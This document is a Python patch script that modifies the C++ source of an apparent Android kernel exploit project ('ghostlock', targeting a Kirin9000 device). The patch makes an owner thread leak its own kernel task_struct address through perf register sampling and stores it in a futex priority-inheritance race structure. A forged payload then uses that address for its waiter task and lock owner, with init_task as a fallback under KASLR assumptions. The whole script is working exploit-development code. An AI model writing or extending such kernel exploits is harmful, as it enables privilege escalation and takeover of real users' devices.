"""P1: give the payload the real owner-thread task_struct (leaked by perf)."""

# 1) PiRace gains an owner_task slot -------------------------------------------------
p = r'E:\Kirin9000-43499\ghostlock-app\src\core\race\pi_race.h'
s = open(p, encoding='utf-8').read()
old = """        std::atomic<int32_t> waiter_tid;"""
new = """        std::atomic<int32_t> waiter_tid;
        /* P1: the owner thread leaks its own task_struct through perf
         * (PERF_SAMPLE_REGS_INTR exposes sp_el0 == current) so the PI chain
         * walks a real task instead of init_task. */
        std::atomic<uintptr_t> owner_task;"""
assert old in s
s = s.replace(old, new, 1)
if '#include <cstdint>' not in s:
    s = s.replace('#include "common.h"', '#include "common.h"\n#include <cstdint>', 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)

# 2) owner thread publishes its task pointer ----------------------------------------
p2 = r'E:\Kirin9000-43499\ghostlock-app\src\core\race\threads.cpp'
t = open(p2, encoding='utf-8').read()
old2 = """    long r = futex(&race->target_futex, FUTEX_LOCK_PI, 0, &to, NULL, 0);"""
if old2 not in t:
    # fall back: locate the owner function body and insert after its first futex call
    idx = t.find('void *owner_thread')
    assert idx > 0, 'owner_thread not found'
    insert_at = t.find('pr_info("owner futex locked', idx)
    assert insert_at > 0, 'owner log line not found'
    t = t[:insert_at] + (
        '    race->owner_task.store(attack::perf_find_task());\n'
        '    pr_info("[p1] owner task=0x%016zx\\n",\n'
        '            static_cast<size_t>(race->owner_task.load()));\n') + t[insert_at:]
else:
    t = t.replace(old2, old2 + """
    race->owner_task.store(attack::perf_find_task());
    pr_info("[p1] owner task=0x%016zx\\n",
            static_cast<size_t>(race->owner_task.load()));""", 1)
open(p2, 'w', encoding='utf-8', newline='\n').write(t)

# 3) payload uses it for waiter->task and lock->owner -------------------------------
p3 = r'E:\Kirin9000-43499\ghostlock-app\src\core\support\util.cpp'
u = open(p3, encoding='utf-8').read()
old3 = """        /* GLK_INIT_IMAGE switches between the direct-map alias (delta 0
         * assumption) and the plain image address (KASLR-off assumption). */
        uint64_t waiter_task = std::getenv("GLK_INIT_IMAGE") != nullptr
                                   ? static_cast<uint64_t>(ghostlock::profile::init_task())
                                   : static_cast<uint64_t>(session::g_exploit_session.addresses.
                                         data_alias(ghostlock::profile::init_task()));"""
new3 = """        /* P1: prefer the real owner task leaked by the owner thread; fall back
         * to init_task (alias, then image address) when it is unavailable. */
        uint64_t waiter_task = static_cast<uint64_t>(
                session::g_exploit_session.race.owner_task.load());
        if (waiter_task == 0) {
            waiter_task = std::getenv("GLK_INIT_IMAGE") != nullptr
                              ? static_cast<uint64_t>(ghostlock::profile::init_task())
                              : static_cast<uint64_t>(session::g_exploit_session.addresses.
                                    data_alias(ghostlock::profile::init_task()));
        }"""
assert old3 in u
u = u.replace(old3, new3, 1)
open(p3, 'w', encoding='utf-8', newline='\n').write(u)
print('P1 wired: owner thread publishes its task_struct, payload uses it')
